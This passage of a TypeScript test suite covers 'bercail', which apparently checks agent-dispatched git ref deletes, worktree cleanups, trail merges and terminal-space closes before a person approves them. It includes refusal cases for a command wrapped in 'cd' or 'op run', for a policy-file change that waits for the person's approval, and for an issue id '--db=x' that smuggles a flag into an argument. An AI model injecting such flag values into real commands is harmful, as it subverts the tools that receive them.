  "a delete of a land ref the trunk replayed with %s pins only where no reason is named",
  async (_name, mine, theirs, under, why) => {
    const { sha, ref } = superseded(mine, theirs, under);
    if (why) await expect(pin(landDelete(ref, sha))).rejects.toThrow(why);
    else await expect(pin(landDelete(ref, sha))).resolves.toMatchObject({ deletes: [{ ref, old: sha }] });
  },
);

test("a delete of a land ref the trunk replayed does not pin when the ref's commit also adds an empty tree", async () => {
  const { sha } = superseded("a\n", "a\n");
  const empty = git("hash-object", "-t", "tree", "/dev/null");
  const input = `${git("ls-tree", sha)}\n040000 tree ${empty}\tempty\n`;
  const tree = execFileSync("git", ["-C", repo, "mktree"], { input, encoding: "utf8" }).trim();
  const old = git("commit-tree", tree, "-p", `${sha}~1`, "-m", "landed with an empty tree");
  const ref = `refs/heads/bercail-land/feature/${old}`;
  git("push", "-q", "origin", `${old}:${ref}`);
  await expect(pin(landDelete(ref, old))).rejects.toThrow(/, and no commit there makes the same change/);
});

test("a delete of a land ref the trunk replayed does not pin in a shallow checkout, which can hide a parent", async () => {
  const { sha, ref } = superseded("a\n", "a\n");
  writeFileSync(join(repo, ".git/shallow"), `${git("rev-parse", "main~2")}\n`);
  await expect(pin(landDelete(ref, sha))).rejects.toThrow(/, and no commit there makes the same change/);
});

test("a delete of a landed CI ref from a subfolder, a relative -C or after a cd is no operation it pins", async () => {
  const { sha, ref } = landed();
  mkdirSync(join(repo, "sub"));
  await expect(pin(landDelete(ref, sha, `${repo}/sub`))).rejects.toThrow(/sub is not the checkout's top folder/);
  expect(guardOperation(landDelete(ref, sha, "repo"), dir, dir)).toMatch(
    /names its checkout as git -C <absolute path>/,
  );
  expect(guardOperation(`cd ${repo} && ${landDelete(ref, sha)}`, dir, dir)).toMatch(/with no cd/);
});

test.each(["src/main.ts", "libexec/bercail.mjs", "libexec/bercail", "./bercail"])(
  "%s never hands off the compiled cleanup grammar to the launcher",
  (cli) => {
    const cwd = cli === "./bercail" ? join(repo, "libexec") : repo;
    for (const args of [repo, `--gone ${repo}.gone`, "run", `run -- off ${repo} / home self ${repo}`, `remove ${repo}`])
      expect(guardOperation(`${cli} cleanup ${args}`, cwd, dir)).toMatch(/launcher/);
    expect(op("bercail cleanup run", cwd)).toStrictEqual({ kind: "cleanup", path: join(cwd, "run") });
  },
);

test.each(["src/main.ts", "libexec/bercail.mjs"])(
  "%s never hands off a runner in place of a pinned operation",
  (cli) => {
    expect(op(`${cli} job merge trail:41`)).toStrictEqual(op("bercail job merge trail:41"));
    for (const args of [`cleanup ${repo}`, "job merge trail:41"])
      expect(guardOperation(`node ${cli} ${args}`, repo, dir)).toMatch(/card would not pin/);
  },
);

test("a cleanup pins the worktree's real path, branch and HEAD; a trail merge, its one change", async () => {
  const worktree = join(dir, "repo.topic");
  git("worktree", "add", "-q", worktree, "feature");
  symlinkSync(worktree, join(dir, "link"));
  expect(await pin(`bercail cleanup ${join(dir, "link")}`)).toStrictEqual({
    kind: "cleanup",
    worktree,
    branch: "refs/heads/feature",
    head: git("rev-parse", "HEAD"),
  });
  const merged = {
    kind: "trail merge",
    checkout: repo,
    trailId: "01TRAIL",
    change: "app/7",
    head: git("rev-parse", "feature"),
    base: "main",
    stack: { beneath: [], base: "main" },
  };
  // A project trail's one open change, among closed and merged ones.
  publishBranches();
  trail([change(6, { status: "merged" }), change(7)]);
  expect(await pin(`cd ${repo} && entire trail merge 41`)).toStrictEqual(merged);
  // Through a change, or the branch: the change show says it came through.
  trail([change(6), change(7, { current: true })]);
  expect(await pin(`cd ${repo} && entire trail merge app/7`)).toStrictEqual(merged);
  expect(await pin(`cd ${repo} && entire trail merge`)).toStrictEqual(merged);
  // From a linked worktree: entire reads its branch's change there, and it merges in the main checkout.
  expect(await pin(`cd ${worktree} && entire trail merge`)).toStrictEqual(merged);
  expect(entireRan("trail show").at(-1)).toBe(`${worktree}|trail show --json`);
  expect(entireRan("trail stack").at(-1)).toBe(`${worktree}|trail stack app/7 --json`);
});

// A handoffs.jsonl line per handoff, as handoff-spawn writes them, under $XDG_STATE_HOME.
const handoffs = (...lines: (Record<string, unknown> | string)[]) => {
  mkdirSync(join(dir, "state/bercail"), { recursive: true });
  writeFileSync(
    join(dir, "state/bercail/handoffs.jsonl"),
    lines.map((line) => (typeof line === "string" ? line : JSON.stringify(line))).join("\n") + "\n",
  );
};

test("a cleanup pins the closed job when bd's workspace gate is busy once", async () => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  handoffs({ path: repo, issue: "bc-1" });
  const bd = join(dir, "bin/bd");
  writeFileSync(bd, `#!/bin/sh\necho '[{"id":"bc-1","status":"closed"}]'\n`);
  busyOnce(bd, "show");
  expect(await pin(`bercail cleanup ${repo}`)).toMatchObject({ job: "bc-1", closedJob: "bc-1" });
});

test("a cleanup pins the job its worktree's latest handoff names and whether it reads closed, stales on a reopen or another job but not on a close, and pins nothing while it cannot read it", async () => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  const worktree = join(dir, "repo.topic");
  git("worktree", "add", "-q", worktree, "feature");
  // bd and bercail job show print each job's record from jobs.json, run in the main checkout.
  const jobs = (records: Record<string, unknown>) => writeFileSync(join(dir, "jobs.json"), JSON.stringify(records));
  const show = `#!/bin/sh\n[ "$PWD" = '${repo}' ] && jq -e --arg id "$2$3" '.[$id]' '${dir}/jobs.json'\n`;
  writeFileSync(join(dir, "bin/bd"), show.replace("$2$3", "$2"), { mode: 0o755 });
  writeFileSync(join(dir, "bin/bercail"), show.replace("$2$3", "$3"), { mode: 0o755 });
  vi.stubEnv("BERCAIL_BIN", join(dir, "bin/bercail"));
  const cleanup = `bercail cleanup ${worktree}`;
  handoffs(
    { path: worktree, issue: "bc-9" },
    { path: join(dir, "other"), issue: "bc-8" },
    { path: worktree, issue: "bc-1" },
  );
  jobs({ "bc-1": [{ id: "bc-1", status: "closed" }], "bc-8": [{ id: "bc-8", status: "open" }] });
  const closed = await pin(cleanup);
  expect(closed).toMatchObject({ kind: "cleanup", worktree, job: "bc-1", closedJob: "bc-1" });
  // Open again: a card asked while it was closed reads as changed.
  jobs({ "bc-1": [{ id: "bc-1", status: "open" }] });
  const open = await pin(cleanup);
  expect(open).toMatchObject({ job: "bc-1" });
  expect(open).not.toHaveProperty("closedJob");
  expect(changedFacts(closed, open)).toStrictEqual(["closedJob changed"]);
  // Closed after a card went up while it was open: no change, as long as it is the same job.
  expect(changedFacts(open, closed)).toStrictEqual([]);
  handoffs({ path: worktree, issue: "bc-1" }, { path: worktree, issue: "bc-2" });
  jobs({ "bc-2": [{ id: "bc-2", status: "closed" }] });
  expect(changedFacts(open, await pin(cleanup))).toStrictEqual(["job changed", "closedJob changed"]);
  handoffs({ path: worktree, issue: "bc-1" });
  // A job bd cannot read is not known to be open, nor known to have changed.
  jobs({});
  await expect(pin(cleanup)).rejects.toThrow(Unchecked);
  await expect(pin(cleanup)).rejects.toThrow(/^the job bc-1: .*bd show bc-1/);
  // A trail job, as bercail job show reads it: complete is closed.
  handoffs({ path: worktree, issue: "trail:7" });
  jobs({ "trail:7": { id: "trail:7", status: "open", phase: "complete" } });
  expect(await pin(cleanup)).toMatchObject({ closedJob: "trail:7" });
  // A handoff that names no job pins none, and a closed job named later is a change.
  handoffs({ path: worktree, branch: "feature" });
  const none = await pin(cleanup);
  expect(none).not.toHaveProperty("job");
  expect(changedFacts(none, closed)).toStrictEqual(["job changed", "closedJob changed"]);
});

test("a space close pins the space's folder and whether it is there, and pins nothing while a terminal it ends works", async () => {
  const folder = join(dir, "repo.gone");
  // herdr-app on PATH prints spaces.json. hc: terminals.json holds each live terminal's
  // record; ls lists them all, get prints one.
  writeFileSync(join(dir, "bin/herdr-app"), `#!/bin/sh\ncat '${dir}/spaces.json'\n`, { mode: 0o755 });
  writeFileSync(
    join(dir, "bin/hc"),
    `#!/bin/sh\nf='${dir}/terminals.json'\n` +
      `[ "$1" = ls ] && exec jq '{terminals: [keys[] | {address: ., state: "live"}]}' "$f"\n` +
      `jq -e --arg a "$2" '.[$a] | select(.) | {address: (.address // $a), state: (if has("state") then .state else "live" end), parent, die_with_parent, labels, status}' "$f" || exit 3\n`,
    { mode: 0o755 },
  );
  vi.stubEnv("HC_BIN", join(dir, "bin/hc"));
  vi.stubEnv("PATH", `${join(dir, "bin")}:${process.env.PATH}`);
  const spaces = (...list: unknown[]) => writeFileSync(join(dir, "spaces.json"), JSON.stringify({ spaces: list }));
  const terminals = (all: Record<string, Record<string, unknown>>) =>
    writeFileSync(join(dir, "terminals.json"), JSON.stringify(all));
  const close = (id: string, more = "") => `cd ${repo} && herdr-app do space.close --id ${id}${more}`;
  const at = (state: string, more: Record<string, unknown> = {}) => ({ status: { state }, ...more });
  // The desk t2 runs under the pane's shell t1; t3 is its sibling, labelled for the space; t4
  // ended. t5, which dies with t2, is named nowhere; t6 outlives t2, and t7 is another space's.
  const pane = { terminal: "t1", sub_agents: ["t2"] };
  spaces(
    { id: "sp1", folder, machine: null, tabs: [{ terminals: [pane, { terminal: "t4" }] }] },
    { id: "sp2", tabs: [] },
  );
  const idle = {
    t1: { status: null },
    t2: at("done", { parent: "t1" }),
    t3: at("idle", { parent: "t2", labels: { "bercail.space": "sp1" } }),
    t5: at("idle", { parent: "t3", die_with_parent: true }),
    t6: at("working", { parent: "t2", die_with_parent: false }),
    t7: at("working", { labels: { "bercail.space": "sp9" } }),
  };
  terminals(idle);
  expect(await pin(close("sp1", " --confirmed true"))).toMatchObject({
    space: `Herdr space sp1 on ${folder}, which is gone`,
  });
  mkdirSync(folder);
  expect(await pin(close("sp1"))).toMatchObject({ space: `Herdr space sp1 on ${folder}, which is there` });
  expect(await pin(close("sp2"))).toMatchObject({ space: "Herdr space sp2, which has no folder" });
  for (const [address, state] of [
    ["t2", "working"],
    ["t3", "blocked"],
    ["t5", "working"],
  ] as const) {
    terminals({ ...idle, [address]: { ...idle[address], status: { state } } });
    await expect(pin(close("sp1"))).rejects.toThrow(`terminal ${address} in Herdr space sp1 is ${state}`);
  }
  // A finished terminal's last status is not work.
  terminals({ ...idle, t5: { ...idle.t5, state: "finished", status: { state: "working" } } });
  expect(await pin(close("sp1"))).toMatchObject({ kind: "command" });
  // What it cannot read is no reason to close: a status with no state, a record with no
  // lifecycle state, another terminal's record, another machine's space, a folder that is
  // not a path.
  terminals({ ...idle, t2: { ...idle.t2, state: null } });
  await expect(pin(close("sp1"))).rejects.toThrow("hc gave no record of terminal t2");
  terminals({ ...idle, t5: { ...idle.t5, status: {} } });
  await expect(pin(close("sp1"))).rejects.toThrow("terminal t5 in Herdr space sp1 does not say its state");
  terminals({ ...idle, t2: { ...idle.t2, address: "t9" } });
  await expect(pin(close("sp1"))).rejects.toThrow("hc gave no record of terminal t2");
  spaces({ id: "sp1", folder, machine: "laptop", tabs: [] }, { id: "sp2", folder: 5, tabs: [] });
  await expect(pin(close("sp1"))).rejects.toThrow("Herdr space sp1 is on another machine");
  await expect(pin(close("sp2"))).rejects.toThrow("herdr-app ls names no folder path for space sp2");
  await expect(pin(close("sp3"))).rejects.toThrow("no Herdr space sp3 is open");
  // With no --id it closes the focused space; a herdr-app the command names by path, or a
  // flag before do, is not the one the guard reads.
  for (const command of [
    `cd ${repo} && herdr-app do space.close`,
    `cd ${repo} && ${join(dir, "bin/herdr-app")} do space.close --id sp1`,
    `cd ${repo} && herdr-app -v do space.close --id sp1`,
  ])
    await expect(pin(command), command).rejects.toThrow(
      "a space close is handed off only as herdr-app do space.close --id <id> [--confirmed true]",
    );
  expect(guardOperation("op run -- herdr-app do space.close --id sp1", repo, dir)).toMatch(
    "it starts herdr-app through op run or a runner",
  );
});

test("a cleanup --gone pins the path, its handoffs' one repo, the last one's branch and their count, and its worker runs bercail cleanup --gone on it", async () => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  const gone = join(dir, "repo.gone");
  symlinkSync(repo, join(dir, "link"));
  const lines = [
    { path: gone, repo: join(dir, "link"), branch: "old" },
    "",
    { path: join(dir, "other"), repo: "/elsewhere", branch: "main" },
    { path: gone, repo: join(dir, "link"), branch: "feature" },
  ];
  handoffs(...lines);
  const facts = { kind: "cleanup", gone: true, path: gone, repo, branch: "feature", handoffs: 2 } as const;
  // As dispatch names it: the path in single quotes.
  const gonePath = op(`bercail cleanup --gone '${gone}'`);
  expect(gonePath).toStrictEqual({ kind: "cleanup", path: gone, gone: true });
  expect(await pinOperation(gonePath)).toStrictEqual(facts);
  expect(runOf(facts)).toStrictEqual({ argv: ["bercail", "cleanup", "--gone", gone], cwd: "/" });
  expect(opTarget(facts)).toBe(gone);
  // A later handoff at that path, of the same repo and branch, moves what a card named.
  handoffs(...lines, { path: gone, repo: join(dir, "link"), branch: "feature" });
  expect(changedFacts(facts, await pinOperation(gonePath))).toStrictEqual(["handoffs changed"]);
});

// bercail-n7yb: a checkout removed by hand left its empty folder, and --gone refused it as still there.
test("a cleanup --gone pins a checkout whose path is an empty folder", async () => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  const gone = join(dir, "repo.gone");
  handoffs({ path: gone, repo, branch: "feature" });
  mkdirSync(gone);
  expect(await pinOperation(op(`bercail cleanup --gone ${gone}`))).toStrictEqual({
    kind: "cleanup",
    gone: true,
    path: gone,
    repo,
    branch: "feature",
    handoffs: 1,
  });
});

// The comments bd prints for an issue, as handoff-spawn left them.
const comments = (...texts: string[]) =>
  writeFileSync(join(dir, "comments.json"), JSON.stringify(texts.map((text) => ({ issue_id: "bc-1", text }))));

test.each(["bd", "desk-issues"])("cleanup reads through %s keep the actor but drop inherited BD_*", async (name) => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  vi.stubEnv("PATH", `${join(dir, "bin")}:${process.env.PATH}`);
  vi.stubEnv("HANDOFF_BD_BIN", name === "bd" ? undefined : join(dir, "bin", name));
  vi.stubEnv("BEADS_ACTOR", "desk");
  vi.stubEnv("BD_ALLOW_MIGRATE", "1");
  vi.stubEnv("BD_ALLOW_REMOTE_MIGRATE", "1");
  vi.stubEnv("BD_OTHER", "");
  writeFileSync(
    join(dir, "bin", name),
    `#!/bin/sh
printf '%s:%s%s%s%s\\n' "$1" "$BEADS_ACTOR" "\${BD_ALLOW_MIGRATE+:local}" "\${BD_ALLOW_REMOTE_MIGRATE+:remote}" "\${BD_OTHER+:other}" >> "$HOME/bd.env"
case "$1" in
  context) printf '{"beads_dir":"%s"}\\n' "$PWD/.beads" ;;
  comments) cat "$HOME/comments.json" ;;
  show) echo '[{"id":"bc-1","status":"open"}]' ;;
esac\n`,
    { mode: 0o755 },
  );
  const gone = join(dir, "repo.feature");
  handoffs({ path: gone, branch: "feature", issue: "bc-1" }, { path: repo, issue: "bc-1" });
  comments(`bercail handoff: linked worktree ${gone} (branch feature)`);
  await pin(`bercail cleanup --gone ${gone}`);
  await pin(`bercail cleanup ${repo}`);
  expect(readFileSync(join(dir, "bd.env"), "utf8")).toBe("context:desk\ncomments:desk\nshow:desk\n");
});

// A handoff from before records carried repo: worktrunk put its checkout beside the main one,
// and handoff-spawn said so on the job's issue in that repo's beads.
test("a cleanup --gone of a handoff with no repo pins the main checkout its path is <repo>.<branch> of, once the issue there names the checkout", async () => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  const gone = join(dir, "repo.simon-topic");
  comments(
    "started",
    `bercail handoff: stage bstack, desk agent pi, linked worktree ${gone} (branch simon/topic). Stay.`,
  );
  handoffs(
    { path: gone, repo: null, branch: "simon/topic", issue: "bc-1" },
    { path: gone, branch: "simon/topic", issue: "bc-1" },
  );
  expect(await pin(`bercail cleanup --gone ${gone}`)).toStrictEqual({
    kind: "cleanup",
    gone: true,
    path: gone,
    repo,
    branch: "simon/topic",
    handoffs: 2,
  });
  expect(readFileSync(join(dir, "bd.argv"), "utf8").trim().split("\n")).toStrictEqual([
    `${repo}|context --json --readonly`,
    `${repo}|comments bc-1 --json --readonly`,
    `${repo}|comments bc-1 --json --readonly`,
  ]);
  // Beside a later handoff that names the repo, it is of that one repo.
  handoffs({ path: gone, branch: "simon/topic", issue: "bc-1" }, { path: gone, repo, branch: "simon/topic" });
  expect(await pin(`bercail cleanup --gone ${gone}`)).toMatchObject({ repo, handoffs: 2 });
});

test.each([
  ["no issue", { branch: "feature" }, () => {}, /names no repo and no issue/],
  ["an issue that reads as a flag", { branch: "feature", issue: "--db=x" }, () => {}, /names no repo and no issue/],
  // A path of another layout can share a repo's prefix; that repo's beads never saw it.
  [
    "an issue whose comments there name no checkout",
    { branch: "feature", issue: "bc-1" },
    () => comments("started"),
    /no comment on bc-1 in .*repo's beads says "linked worktree .*repo\.feature \(branch feature\)"/,
  ],
  [
    "an issue whose comment names another checkout",
    { branch: "feature", issue: "bc-1" },
    () => comments(`bercail handoff: stage bstack, linked worktree ${join(dir, "repo.feature2")} (branch feature)`),
    /no comment on bc-1/,
  ],
  // A note that quotes the path is not the handoff that made the checkout.
  [
    "an issue whose only mention of the checkout is not a handoff's",
    { branch: "feature", issue: "bc-1" },
    () => comments(`saw linked worktree ${join(dir, "repo.feature")} (branch feature) go`),
    /no comment on bc-1/,
  ],
  // The comment is right, but bd read it from another repo's store.
  [
    "a bd that reads another store",
    { branch: "feature", issue: "bc-1" },
    () => {
      comments(`bercail handoff: stage bstack, linked worktree ${join(dir, "repo.feature")} (branch feature).`);
      vi.stubEnv("BEADS_DIR", join(dir, "other/.beads"));
    },
    /bd in .*repo reads another store than .*repo\/\.beads/,
  ],
  ["an issue bd cannot read", { branch: "feature", issue: "bc-1" }, () => {}, /comments\.json/],
  // A bare repo lists itself first, as a main checkout does, and has no top folder.
  [
    "a prefix that is a bare repo",
    { branch: "feature", issue: "bc-1" },
    () => {
      rmSync(repo, { recursive: true });
      execFileSync("git", ["init", "-q", "--bare", repo]);
    },
    /must be run in a work tree/,
  ],
])("a cleanup --gone of a handoff with no repo and %s does not pin", async (_name, handoff, setup, why) => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  const gone = join(dir, "repo.feature");
  handoffs({ path: gone, ...handoff });
  setup();
  await expect(pin(`bercail cleanup --gone ${gone}`)).rejects.toThrow(why);
});

test.each([
  [
    "a folder with a file in it",
    () => {
      mkdirSync(join(dir, "repo.gone"));
      writeFileSync(join(dir, "repo.gone/.hidden"), "");
    },
    /repo\.gone is still there/,
  ],
  [
    "an empty folder reached through a link in its path",
    () => {
      mkdirSync(join(dir, "real/repo.gone"), { recursive: true });
      symlinkSync(join(dir, "real"), join(dir, "via"));
      handoffs({ path: join(dir, "via/repo.gone"), repo });
      return join(dir, "via/repo.gone");
    },
    /via\/repo\.gone is still there/,
  ],
  [
    "a link to an empty folder",
    () => {
      mkdirSync(join(dir, "empty"));
      symlinkSync(join(dir, "empty"), join(dir, "repo.gone"));
    },
    /repo\.gone is still there/,
  ],
  ["a path no handoff names", () => handoffs({ path: join(dir, "other"), repo }), /no handoff names/],
  ["a handoff with no repo or branch", () => handoffs({ path: join(dir, "repo.gone") }), /name no one repo/],
  [
    "a handoff with no repo whose path is not <repo>.<branch>",
    () => handoffs({ path: join(dir, "repo.gone"), branch: "feature" }),
    /name no one repo/,
  ],
  [
    "a handoff with no repo whose path is <branch> alone",
    () => {
      handoffs({ path: join(dir, ".feature"), branch: "feature" });
      return join(dir, ".feature");
    },
    /name no one repo/,
  ],
  // The folder its path names is a linked worktree, not the main checkout handoff-spawn records.
  [
    "a handoff with no repo whose path names a linked worktree",
    () => {
      git("worktree", "add", "-q", join(dir, "repo.other"), "feature");
      handoffs({ path: join(dir, "repo.other.gone"), branch: "gone" });
      return join(dir, "repo.other.gone");
    },
    /name .*repo\.other, which is not a repo's main checkout/,
  ],
  // Dispatch retires every handoff at the path: one repo's policy cannot speak for another's.
  [
    "handoffs of two repos",
    () => handoffs({ path: join(dir, "repo.gone"), repo: "/elsewhere" }, { path: join(dir, "repo.gone"), repo }),
    /name no one repo/,
  ],
  [
    "an earlier handoff with no repo",
    () => handoffs({ path: join(dir, "repo.gone") }, { path: join(dir, "repo.gone"), repo }),
    /name no one repo/,
  ],
  [
    "a ledger with a line that is not JSON",
    () => handoffs("", "not json", { path: join(dir, "repo.gone"), repo }),
    /handoffs.jsonl line 2 is not a JSON object/,
  ],
  // jq's select cannot read a string's .path, so bercail cleanup --gone would fail on it.
  [
    "a ledger with a line that is not an object",
    () => handoffs({ path: join(dir, "repo.gone"), repo }, '"text"'),
    /handoffs.jsonl line 2 is not a JSON object/,
  ],
  [
    "a relative XDG_STATE_HOME, which bercail reads from /",
    () => {
      vi.stubEnv("XDG_STATE_HOME", "state");
      vi.stubEnv("HOME", dir);
    },
    /state folder .* not an absolute path/,
  ],
  [
    "an XDG_STATE_HOME with ..",
    () => {
      vi.stubEnv("XDG_STATE_HOME", `${dir}/state/bercail/..`);
    },
    /state folder .* without \.\./,
  ],
  [
    "a handoff whose branch is not text",
    () => handoffs({ path: join(dir, "repo.gone"), repo, branch: 7 }),
    /branch that is not text/,
  ],
  [
    "a path in a folder it cannot read",
    () => {
      mkdirSync(join(dir, "locked"));
      handoffs({ path: join(dir, "locked/repo.gone"), repo });
      chmodSync(join(dir, "locked"), 0);
      return join(dir, "locked/repo.gone");
    },
    /EACCES/,
  ],
  [
    "a handoff whose repo is a folder inside one",
    () => {
      mkdirSync(join(repo, "sub"));
      handoffs({ path: join(dir, "repo.gone"), repo: join(repo, "sub") });
    },
    /not a repo's top folder/,
  ],
  [
    "a checkout git still lists as a worktree",
    () => {
      git("worktree", "add", "-q", join(dir, "repo.gone"), "feature");
      rmSync(join(dir, "repo.gone"), { recursive: true });
    },
    /git still lists .*repo\.gone as a worktree; run git -C .* worktree prune first/,
  ],
])("a cleanup --gone of %s does not pin", async (_name, setup, why) => {
  vi.stubEnv("XDG_STATE_HOME", join(dir, "state"));
  handoffs({ path: join(dir, "repo.gone"), repo });
  const path = setup() ?? join(dir, "repo.gone");
  try {
    await expect(pin(`bercail cleanup --gone ${path}`)).rejects.toThrow(why);
  } finally {
    if (existsSync(join(dir, "locked"))) chmodSync(join(dir, "locked"), 0o755);
  }
});

test("a trail job merge pins its trail's change as a trail merge does, and its worker runs bercail job merge on it", async () => {
  const merged = {
    kind: "trail merge",
    checkout: repo,
    trailId: "01TRAIL",
    change: "app/7",
    head: git("rev-parse", "feature"),
    base: "main",
    stack: { beneath: [] as string[], base: "main" },
    job: "trail:41",
  } as const;
  publishBranches();
  trail([change(6, { status: "merged" }), change(7)]);
  expect(await pin(`bercail job merge trail:41 --repo ${repo}`)).toStrictEqual(merged);
  expect(await pin(`cd ${repo} && bercail job merge trail:41`)).toStrictEqual(merged);
  // From a linked worktree it is read in the main checkout, where the worker runs it.
  const worktree = join(dir, "repo.topic");
  git("worktree", "add", "-q", worktree, "feature");
  expect(await pin(`cd ${worktree} && bercail job merge trail:41`)).toStrictEqual(merged);
  expect(entireRan("trail show").at(-1)).toBe(`${repo}|trail show 41 --json`);
  expect(entireRan("trail stack").at(-1)).toBe(`${repo}|trail stack app/7 --json`);
  expect(runOf(merged)).toStrictEqual({
    argv: ["bercail", "job", "merge", "trail:41", "--change", "app/7", "--repo", repo],
    cwd: repo,
  });
  // A change it names is read through the change, and must be its trail's.
  trail([change(6), change(7, { current: true })]);
  expect(await pin(`bercail job merge trail:41 --change app/7 --repo ${repo}`)).toStrictEqual(merged);
  await expect(pin(`bercail job merge trail:42 --change app/7 --repo ${repo}`)).rejects.toThrow(
    /app\/7 is not a change of trail:42/,
  );
  // Several open changes and none named: the person cannot tell which one the card merges.
  await expect(pin(`bercail job merge trail:41 --repo ${repo}`)).rejects.toThrow(/2 open changes; name one/);
});

// bercail-vjph: Lesentiel's trail 108 merged a new policy file that nothing then trusted.
test("a trail merge that edits the policy file pins its head's file's sha256, waits for the person, and never runs under shep_may_run", async () => {
  const text = 'push = "main"\nmerge_reversible = true\n';
  git("checkout", "-q", "feature");
  mkdirSync(join(repo, ".bercail"));
  writeFileSync(join(repo, ".bercail/policy.toml"), text);
  git("add", "-f", ".bercail/policy.toml");
  git("commit", "-q", "-m", "policy");
  git("checkout", "-q", "main");
  publishBranches();
  trail([change(7)]);
  const hash = createHash("sha256").update(text).digest("hex");
  // Its diff shows as text even where an attribute would make git call it binary.
  writeFileSync(join(repo, ".git/info/attributes"), ".bercail/policy.toml -diff\n");
  // origin/HEAD names the trunk even beside a local branch that git would abbreviate it like.
  git("update-ref", "refs/remotes/origin/main", "main");
  git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/main");
  git("branch", "origin/main", "main");

  const job = await pin(`bercail job merge trail:41 --repo ${repo}`);
  const bare = await pin(`cd ${repo} && entire trail merge 41`);

  const diff = git("diff", "--text", "main", "feature", "--", ".bercail/policy.toml");
  expect(job).toMatchObject({ head: git("rev-parse", "feature"), policyTrust: { sha256: hash, diff } });
  expect(diff).toContain('+push = "main"');
  expect(bare).toMatchObject({ policyTrust: { sha256: hash, diff } });
  const why = "app/7 changes the repo's .bercail/policy.toml, and only the person's Allow trusts it";
  expect(await guardDefault(job)).toStrictEqual({ defaults: false, why });
  expect(await withoutCard(job)).toStrictEqual({ run: false, why });
});

test("a trail merge pins no policy file when its change leaves that file alone, deletes it, takes other trails with it, or lands off the trunk", async () => {
  mkdirSync(join(repo, ".bercail"));
  writeFileSync(join(repo, ".bercail/policy.toml"), 'push = "ask"\n');
  git("add", "-f", ".bercail/policy.toml");
  git("commit", "-q", "-m", "policy");
  git("branch", "-f", "feature");
  git("checkout", "-q", "feature");
  writeFileSync(join(repo, "app.txt"), "app\n");
  git("add", "app.txt");
  git("commit", "-q", "-m", "app");
  git("checkout", "-q", "main");
  publishBranches();
  trail([change(7)]);

  const untouched = await pin(`bercail job merge trail:41 --repo ${repo}`);
  git("checkout", "-q", "feature");
  git("rm", "-q", ".bercail/policy.toml");
  git("commit", "-q", "-m", "no policy");
  git("checkout", "-q", "main");
  publishBranches();
  trail([change(7)]);
  const deleted = await pin(`bercail job merge trail:41 --repo ${repo}`);
  // The change edits it now, but with a trail beneath it, or onto release as the trunk.
  git("checkout", "-q", "feature");
  mkdirSync(join(repo, ".bercail"), { recursive: true });
  writeFileSync(join(repo, ".bercail/policy.toml"), 'push = "main"\n');
  git("add", "-f", ".bercail/policy.toml");
  git("commit", "-q", "-m", "looser");
  git("checkout", "-q", "main");
  publishBranches();
  trail([change(7)]);
  stack({ base: "main", position: 2, pull_requests: [{ trail_number: 6 }, { trail_number: 7, current: true }] });
  const stacked = await pin(`bercail job merge trail:41 --repo ${repo}`);
  stack(null);
  git("update-ref", "refs/remotes/origin/release", "main");
  git("symbolic-ref", "refs/remotes/origin/HEAD", "refs/remotes/origin/release");
  const elsewhere = await pin(`bercail job merge trail:41 --repo ${repo}`);
  // With no origin/HEAD, the trunk is main, not the branch the main checkout has out.
  git("symbolic-ref", "--delete", "refs/remotes/origin/HEAD");
  git("branch", "release", "main");
  git("push", "-q", "origin", "release");
  git("checkout", "-q", "release");
  trail([change(7, { base: "release" })]);
  const checkedOut = await pin(`bercail job merge trail:41 --repo ${repo}`);

  for (const facts of [untouched, deleted, stacked, elsewhere, checkedOut])
    expect(facts).not.toHaveProperty("policyTrust");
  expect(checkedOut).toMatchObject({ base: "release", stack: { beneath: [], base: "release" } });
  expect(stacked).toMatchObject({ stack: { beneath: ["app/6"] } });
  expect(elsewhere).toMatchObject({ head: git("rev-parse", "feature") });
});

test("a trail merge whose policy file holds a byte a card cannot show makes no card", async () => {
  git("checkout", "-q", "feature");
  mkdirSync(join(repo, ".bercail"));
  writeFileSync(join(repo, ".bercail/policy.toml"), 'push = "main"\0\n');
  git("add", "-f", ".bercail/policy.toml");
  git("commit", "-q", "-m", "policy");
  git("checkout", "-q", "main");
  publishBranches();
  trail([change(7)]);

  const pinned = pin(`bercail job merge trail:41 --repo ${repo}`);

  await expect(pinned).rejects.toThrow(/policy\.toml at [0-9a-f]{12} holds text a card cannot show as it is/);
});

// bercail-6kii: trail 108's card was withdrawn as moved while entire still showed its one
// open change at the pinned head. Entire 0.13.5 shows assignees, and an open change's
// mergeability is null while it has no snapshot or could not read one.
test("a trail merge whose open change entire shows with no merge state is unchecked, not moved, and carries what entire showed", async () => {
  const assigned = { status: "open", assignees: ["ulid:01KX97HZFKM3P3CM6PGV109DN9"] };
  const shown = () => readFileSync(join(dir, "trail.json"), "utf8");
  const merge = op(`bercail job merge trail:41 --repo ${repo}`);
  publishBranches();
  trail([change(7)], assigned);
  const was = await pinOperation(merge);
  expect(was).toMatchObject({ change: "app/7", head: git("rev-parse", "feature"), job: "trail:41" });

  trail([change(7, { mergeability: null })], assigned);
  const read = pinOperation(merge);
  await expect(read).rejects.toThrow(Unchecked);
  await expect(read).rejects.toMatchObject({
    message: "the change's head: entire trail show gives no merge state for it now",
    shown: shown(),
  });
  // Through the change, as a bare merge names it, the same.
  trail([change(7, { current: true, mergeability: null })], assigned);
  await expect(pinOperation(op(`cd ${repo} && entire trail merge app/7`))).rejects.toThrow(Unchecked);
  // A merged change has none either, and that one moved.
  trail([change(7, { status: "merged", mergeability: null })], assigned);
  const merged = pinOperation(merge);
  await expect(merged).rejects.not.toThrow(Unchecked);
  await expect(merged).rejects.toMatchObject({
    message: "the trail has 0 open changes; name one as <repo>/<number>",
    shown: shown(),
  });
  // Output that is not JSON goes with the error, never in its message.
  writeFileSync(join(dir, "trail.json"), "Please log in to Entire");
  const garbled = pinOperation(merge);
  await expect(garbled).rejects.toMatchObject({
    message: "entire trail show failed: its output is not JSON (trails need the network and Entire's login)",
    shown: "Please log in to Entire",
  });
  trail([change(7)], assigned);
  expect(changedFacts(was, await pinOperation(merge))).toStrictEqual([]);
});

test("a bare trail merge refuses a change behind its base on origin until its branch catches up", async () => {
